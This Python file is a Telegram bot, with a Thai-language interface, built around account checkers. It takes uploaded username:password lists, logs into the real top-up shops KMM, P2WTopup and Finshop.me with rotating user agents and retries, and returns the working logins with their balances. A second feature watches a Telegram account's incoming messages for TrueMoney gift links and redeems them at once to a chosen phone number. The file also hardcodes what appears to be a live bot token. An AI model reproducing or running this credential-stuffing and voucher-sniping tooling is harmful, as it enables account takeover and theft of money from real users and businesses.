import logging
import os
import asyncio
import threading
import time
import json
import re
import random
from typing import Dict, List, Tuple
from datetime import datetime, timezone, timedelta
from urllib.parse import unquote
from telegram import Update, InputFile, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import ApplicationBuilder, CommandHandler, MessageHandler, filters, ContextTypes, CallbackQueryHandler

import requests
from bs4 import BeautifulSoup
from fake_useragent import UserAgent
from telethon import TelegramClient, events

# Config
TOKEN = os.getenv("TELEGRAM_BOT_TOKEN", "8486163699:AAEDgvgqubIGVSOynWJ1kInhbPkg4BrfHOk")

# KMM Config
KMM_LOGIN_URL = "https://kmm-th.com/"
KMM_ACCOUNT_URL = "https://kmm-th.com/"
KMM_EXPECTED_BALANCE_CLASS = "top-balance"

# P2W Config
P2W_LOGIN_URL = "https://api.p2wtopup.com/api/v1/auth/signin"

# Finshop Config
FINSHOP_LOGIN_URL = "https://finshop.me/system/login.php"
FINSHOP_PROFILE_URL = "https://finshop.me/?page=profile"

# Gafiw Config
GAFIW_LOGIN_URL = "https://gafiwshop.xyz/api/login"
GAFIW_BASE_URL = "https://gafiwshop.xyz/"

# OverTopup Config
OVERTOPUP_BASE_URL = "https://www.overtopup.com"

# TermGame Config
TERM_LOGIN_URL = "https://term.in.th/api/signin"
TERM_ACCOUNT_URL = "https://term.in.th/member/account"

MAX_THREADS = 10
TIMEOUT = 15
MAX_RETRIES = 3

# Logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)

ua = UserAgent()

# Global state to track background tasks and context
active_tasks = {}
context_data = {}

class AccountCheckerBase:
    def __init__(self, bot, chat_id, accounts: List[Tuple[str, str]], service_name: str, results_prefix: str):
        self.bot = bot
        self.chat_id = chat_id
        self.accounts = accounts
        self.service_name = service_name
        self.success = 0
        self.fail = 0
        self.error = 0
        self.lock = threading.Lock()
        self.is_running = True
        self.results_file = f"results_{results_prefix}_{chat_id}_{int(time.time())}.txt"
        self.success_accounts = []

    async def update_status(self):
        last_text = ""
        while self.is_running:
            with self.lock:
                total = len(self.accounts)
                checked = self.success + self.fail + self.error
                text = (f"📊 {self.service_name} Status Update:\n"
                        f"✅ Success: {self.success}\n"
                        f"❌ Failed: {self.fail}\n"
                        f"⚠️ Errors: {self.error}\n"
                        f"🔄 Progress: {checked}/{total}")
            
            if text != last_text:
                try:
                    await self.bot.send_message(chat_id=self.chat_id, text=text)
                    last_text = text
                except Exception as e:
                    logging.error(f"Failed to update status: {e}")
            
            if checked >= total:
                break
            await asyncio.sleep(5)

    def process_result(self, username, password, balance):
        with self.lock:
            if balance is not None:
                self.success += 1
                self.success_accounts.append((username, password, balance))
                with open(self.results_file, "a", encoding="utf-8") as f:
                    f.write(f"{username}:{password} - Balance: {balance}\n")
            else:
                self.fail += 1

    def run(self):
        from concurrent.futures import ThreadPoolExecutor
        with ThreadPoolExecutor(max_workers=MAX_THREADS) as executor:
            for user, pwd in self.accounts:
                executor.submit(self.safe_check_account, user, pwd)
        self.is_running = False

    def safe_check_account(self, username, password):
        try:
            self.check_account(username, password)
        except Exception as e:
            logging.error(f"Error checking account {username}: {e}")
            with self.lock:
                self.error += 1

    def check_account(self, username, password):
        raise NotImplementedError

class KMMChecker(AccountCheckerBase):
    def __init__(self, bot, chat_id, accounts):
        super().__init__(bot, chat_id, accounts, "KMM", "kmm")

    def get_csrf(self, session):
        resp = session.get(KMM_LOGIN_URL, headers={"User-Agent": ua.random}, timeout=TIMEOUT)
        resp.raise_for_status()
        soup = BeautifulSoup(resp.text, "html.parser")
        csrf_input = soup.find("input", {"name": "_csrf"})
        if not csrf_input:
            raise Exception("CSRF token not found")
        return csrf_input.get("value")

    def login_and_get_balance(self, username, password):
        session = requests.Session()
        headers = {
            "User-Agent": ua.random,
            "Referer": KMM_LOGIN_URL,
            "Origin": KMM_LOGIN_URL
        }
        session.headers.update(headers)

        for attempt in range(MAX_RETRIES):
            try:
                csrf_token = self.get_csrf(session)
                payload = {
                    "LoginForm[username]": username,
                    "LoginForm[password]": password,
                    "_csrf": csrf_token
                }
                login_resp = session.post(KMM_LOGIN_URL, data=payload, headers=headers, allow_redirects=False, timeout=TIMEOUT)
                
                if login_resp.status_code == 302:
                    account_resp = session.get(KMM_ACCOUNT_URL, headers=headers, timeout=TIMEOUT)
                    soup = BeautifulSoup(account_resp.text, "html.parser")
                    balance_tag = soup.find("a", class_=KMM_EXPECTED_BALANCE_CLASS)
                    if balance_tag:
                        return balance_tag.text.strip()
                    return "Logged in (No balance shown)"
                return None
            except Exception:
                if attempt < MAX_RETRIES - 1:
                    continue
                return None

    def check_account(self, username, password):
        balance = self.login_and_get_balance(username, password)
        self.process_result(username, password, balance)

class P2WChecker(AccountCheckerBase):
    def __init__(self, bot, chat_id, accounts):
        super().__init__(bot, chat_id, accounts, "P2WTOPUP", "p2w")
        self.headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Mobile Safari/537.36",
            'Content-Type': "application/json",
            'sec-ch-ua-platform': '"Android"',
            'origin': "https://p2wtopup.com",
            'referer': "https://p2wtopup.com/"
        }

    def login_and_get_balance(self, email, password):
        try:
            payload = {
                "email": email,
                "password": password
            }
            response = requests.post(
                P2W_LOGIN_URL, 
                data=json.dumps(payload), 
                headers=self.headers,
                timeout=TIMEOUT
            )
            
            if response.status_code == 200:
                data = response.json()
                return self.get_balance(data)
            return None
        except Exception:
            return None

    def get_balance(self, response_data):
        try:
            if response_data:
                if 'user' in response_data and 'balance' in response_data['user']:
                    return float(response_data['user']['balance'])
                elif 'data' in response_data:
                    if 'balance' in response_data['data']:
                        return float(response_data['data']['balance'])
                    elif 'user' in response_data['data'] and 'balance' in response_data['data']['user']:
                        return float(response_data['data']['user']['balance'])
            return None 
        except Exception:
            return None

    def check_account(self, email, password):
        balance = self.login_and_get_balance(email, password)
        self.process_result(email, password, balance)

class FinshopChecker(AccountCheckerBase):
    def __init__(self, bot, chat_id, accounts):
        super().__init__(bot, chat_id, accounts, "Finshop.me", "finshop")

    def login_and_get_balance(self, username, password):
        session = requests.Session()
        headers = {
            'User-Agent': ua.random,
            'Origin': 'https://finshop.me',
            'Referer': 'https://finshop.me/?page=login'
        }
        
        try:
            login_payload = {'username': username, 'password': password}
            login_response = session.post(FINSHOP_LOGIN_URL, data=login_payload, headers=headers, timeout=TIMEOUT)
            
            if login_response.status_code != 200 or 'error' in login_response.text.lower():
                return None
            
            profile_response = session.get(FINSHOP_PROFILE_URL, headers=headers, timeout=TIMEOUT)
            if profile_response.status_code != 200 or 'login' in profile_response.url:
                return None
            
            match = re.search(r'(?:Balance|ยอดเงินคงเหลือ|เครดิต)[^\d\n<]{0,20}?([\d,]+\.?\d*)', profile_response.text, re.IGNORECASE)
            if match:
                return match.group(1)
            
            soup = BeautifulSoup(profile_response.text, 'html.parser')
            for inp in soup.find_all('input'):
                val = inp.get('value', '').strip()
                if val and re.match(r'^[\d,]+\.?\d*$', val):
                    prev = inp.find_previous(['label', 'span', 'div'])
                    if prev:
                        text = prev.get_text().strip()
                        if ('Balance' in text or 'ยอดเงิน' in text) and 'Total' not in text:
                             return val
            return None
        except Exception:
            return None

    def check_account(self, username, password):
        balance = self.login_and_get_balance(username, password)
        self.process_result(username, password, balance)

# ================= ดักซองเทเรแกม (Function 8) =================
async def gift_auto_redeem_task(bot, chat_id, config_data):
    try:
        api_id = int(config_data.get('TELEGRAM_API_ID'))
        api_hash = config_data.get('TELEGRAM_API_HASH')
        login_phone = config_data.get('TELEGRAM_LOGIN_PHONE')
        redeem_phone = config_data.get('TRUEMONEY_REDEEM_PHONE')
        bot_token = config_data.get('TELEGRAM_BOT_TOKEN')
        target_chat_id = config_data.get('TELEGRAM_CHAT_ID')
        
        regexx = "https://gift.truemoney.com/campaign/?v="
        session_name = f"user_session_{chat_id}"
        client = TelegramClient(session_name, api_id, api_hash, system_version="4.16.30-vxCUSTOM")

        @client.on(events.NewMessage)
        async def handler(event):
            text = event.raw_text
            if regexx not in text:
                return

            try:
                linkgift = text.split(regexx)[-1].split()[0]
                response = requests.post(
                    f"https://gift.truemoney.com/campaign/vouchers/{linkgift}/redeem",
                    json={"mobile": redeem_phone, "voucher_hash": linkgift},
                    headers={
                        "Accept": "application/json",
                        "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 15_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.0 Mobile/15E148 Safari/604.1",
                        "Content-Type": "application/json",
                        "Origin": "https://gift.truemoney.com",
                        "Referer": f"https://gift.truemoney.com/campaign/?v={linkgift}"
                    },
                    timeout=15
                )

                if response.status_code == 200:
                    data = response.json().get("data", {})
                    amount = data.get("voucher", {}).get("amount_baht", "Unknown")
                    msg = f"🎉 <b>รับเงินสำเร็จ!</b>\n💵 จำนวน: {amount} บาท"
                else:
                    msg = f"🚫 <b>รับไม่สำเร็จ</b>\nสถานะ: {response.status_code}"

                notify_url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
                requests.post(notify_url, json={"chat_id": target_chat_id, "text": msg, "parse_mode": "HTML"}, timeout=10)
            except Exception as e:
                logging.error(f"Gift Redeem Error: {e}")

        active_tasks[chat_id] = client

        await client.connect()
        if not await client.is_user_authorized():
            sent = await client.send_code_request(login_phone)
            await bot.send_message(chat_id=chat_id, text="🔑 กรุณาส่งรหัส Login Code (5 หลัก)\n⚠️ เพื่อป้องกัน Telegram บล็อกรหัส:\nกรุณาส่งโดยการเว้นวรรค เช่น 1 2 3 4 5\nหรือใส่จุด เช่น 1.2.3.4.5")
            
            code = None
            start_wait = time.time()
            while time.time() - start_wait < 300: # Wait 5 mins max
                if chat_id in context_data and 'temp_code' in context_data[chat_id]:
                    code = context_data[chat_id].pop('temp_code')
                    break
                await asyncio.sleep(1)

            if not code:
                await bot.send_message(chat_id=chat_id, text="❌ รอรหัสนานเกินไป กรุณาเริ่มใหม่")
                return

            try:
                code = ''.join(filter(str.isdigit, code))
                await client.sign_in(login_phone, code, phone_code_hash=sent.phone_code_hash)
            except Exception as e:
                if "password" in str(e).lower():
                    await bot.send_message(chat_id=chat_id, text="❌ บัญชีนี้ติด 2FA (Two-Step Verification) ระบบนี้ยังไม่รองรับ")
                    return
                raise e
        await bot.send_message(chat_id=chat_id, text="✅ ดักซองเทเรแกม เริ่มทำงานแล้ว! ระบบจะทำงานค้างไว้จนกว่าจะพิมพ์ /stop")
        await client.run_until_disconnected()
        
    except Exception as e:
        logging.error(f"Gift Task Error for {chat_id}: {e}")
        await bot.send_message(chat_id=chat_id, text=f"❌ ดักซองเทเรแกม ผิดพลาด: {e}")
    finally:
        if chat_id in active_tasks:
            del active_tasks[chat_id]

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("1. KMM", callback_data='kmm'), InlineKeyboardButton("2. P2WTOPUP", callback_data='p2w')],
        [InlineKeyboardButton("3. Finshop.me", callback_data='finshop'), InlineKeyboardButton("8. ดักซองเทเรแกม", callback_data='gift_redeem')]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    await update.message.reply_text("👋 สวัสดีครับ! เลือกบริการที่ต้องการตรวจสอบ:", reply_markup=reply_markup)

async def stop_redeem(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.message.chat_id
    if chat_id in active_tasks:
        client = active_tasks[chat_id]
        await client.disconnect()
        del active_tasks[chat_id]
        await update.message.reply_text("🛑 หยุดการทำงาน ดักซองเทเรแกม เรียบร้อยแล้ว")
    else:
        await update.message.reply_text("⚠️ ไม่พบระบบ ดักซองเทเรแกม ที่กำลังทำงานอยู่")

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    context.user_data['mode'] = query.data
    services = {
        'kmm': "KMM", 'p2w': "P2WTOPUP", 'finshop': "Finshop.me", 'gift_redeem': "ดักซองเทเรแกม"
    }
    service_name = services.get(query.data, "Unknown")
    
    if query.data == 'gift_redeem':
        await query.edit_message_text(f"✅ คุณเลือก: {service_name}\n📂 กรุณาส่งไฟล์ .txt ที่มีค่า Configuration\n\nTELEGRAM_API_ID = \"\"\nTELEGRAM_API_HASH = \"\"\nTELEGRAM_LOGIN_PHONE = \"\"\nTRUEMONEY_REDEEM_PHONE = \"\"\nTELEGRAM_BOT_TOKEN =\"\"\nTELEGRAM_CHAT_ID = \"\"")
    else:
        await query.edit_message_text(f"✅ คุณเลือก: {service_name}\n📂 กรุณาส่งไฟล์ .txt ที่มีรายการบัญชี (format: user:pass)")

async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    mode = context.user_data.get('mode')
    if not mode:
        await update.message.reply_text("⚠️ กรุณาเลือกบริการก่อน โดยพิมพ์ /start")
        return

    doc = update.message.document
    if not doc.file_name.endswith('.txt'):
        await update.message.reply_text("❌ กรุณาส่งไฟล์นามสกุล .txt เท่านั้น")
        return

    file = await context.bot.get_file(doc.file_id)
    file_path = f"temp_{update.message.chat_id}.txt"
    await file.download_to_drive(file_path)

    if mode == 'gift_redeem':
        if update.message.chat_id in active_tasks:
            await update.message.reply_text("⚠️ ระบบ ดักซองเทเรแกม ของคุณกำลังทำงานอยู่แล้ว")
            return

        config = {}
        try:
            with open(file_path, "r", encoding="utf-8") as f:
                content = f.read()
                for key in ['TELEGRAM_API_ID', 'TELEGRAM_API_HASH', 'TELEGRAM_LOGIN_PHONE', 'TRUEMONEY_REDEEM_PHONE', 'TELEGRAM_BOT_TOKEN', 'TELEGRAM_CHAT_ID']:
                    match = re.search(f'{key}\s*=\s*"(.*?)"', content)
                    if match:
                        config[key] = match.group(1)
            
            if len(config) < 6:
                await update.message.reply_text("❌ รูปแบบไฟล์ไม่ถูกต้อง กรุณาใส่ค่าให้ครบทั้ง 6 รายการ")
                return

            asyncio.create_task(gift_auto_redeem_task(context.bot, update.message.chat_id, config))
            await update.message.reply_text("⏳ กำลังเริ่มระบบ... กรุณารอรหัสยืนยันจาก Telegram")
        except Exception as e:
            await update.message.reply_text(f"❌ เกิดข้อผิดพลาด: {e}")
        return

    await update.message.reply_text("⏳ กำลังเริ่มตรวจสอบ...")
    accounts = []
    try:
        with open(file_path, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if ":" in line:
                    parts = line.split(":", 1)
                    accounts.append((parts[0].strip(), parts[1].strip()))
    except Exception as e:
        await update.message.reply_text(f"❌ อ่านไฟล์ผิดพลาด: {e}")
        return

    if not accounts:
        await update.message.reply_text("❌ ไม่พบรายการบัญชี")
        return

    checker_class = {'kmm': KMMChecker, 'p2w': P2WChecker, 'finshop': FinshopChecker}.get(mode)
    if checker_class:
        checker = checker_class(context.bot, update.message.chat_id, accounts)
        status_task = asyncio.create_task(checker.update_status())
        
        async def finish_check():
            # Run the blocking checker in a thread
            await asyncio.to_thread(checker.run)
            # Send results file after completion
            if os.path.exists(checker.results_file):
                with open(checker.results_file, 'rb') as f:
                    await context.bot.send_document(
                        chat_id=update.message.chat_id,
                        document=f,
                        filename=f"{mode}_results.txt",
                        caption=f"✅ ตรวจสอบ {mode.upper()} เสร็จสิ้น!"
                    )
                os.remove(checker.results_file)
            else:
                await context.bot.send_message(chat_id=update.message.chat_id, text="❌ ตรวจสอบเสร็จสิ้น แต่ไม่พบรายการที่ผ่าน")

        asyncio.create_task(finish_check())

async def handle_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.message.chat_id
    text = update.message.text.strip()
    digits = ''.join(filter(str.isdigit, text))
    if len(digits) == 5:
        if chat_id not in context_data:
            context_data[chat_id] = {}
        context_data[chat_id]['temp_code'] = digits
        await update.message.reply_text(f"📥 ได้รับรหัส {digits} แล้ว...")

if __name__ == '__main__':
    loop = asyncio.get_event_loop()
    application = ApplicationBuilder().token(TOKEN).build()
    
    application.add_handler(CommandHandler('start', start))
    application.add_handler(CommandHandler('stop', stop_redeem))
    application.add_handler(CallbackQueryHandler(button_handler))
    application.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    application.add_handler(MessageHandler(filters.TEXT & (~filters.COMMAND), handle_text))
    
    application.run_polling()
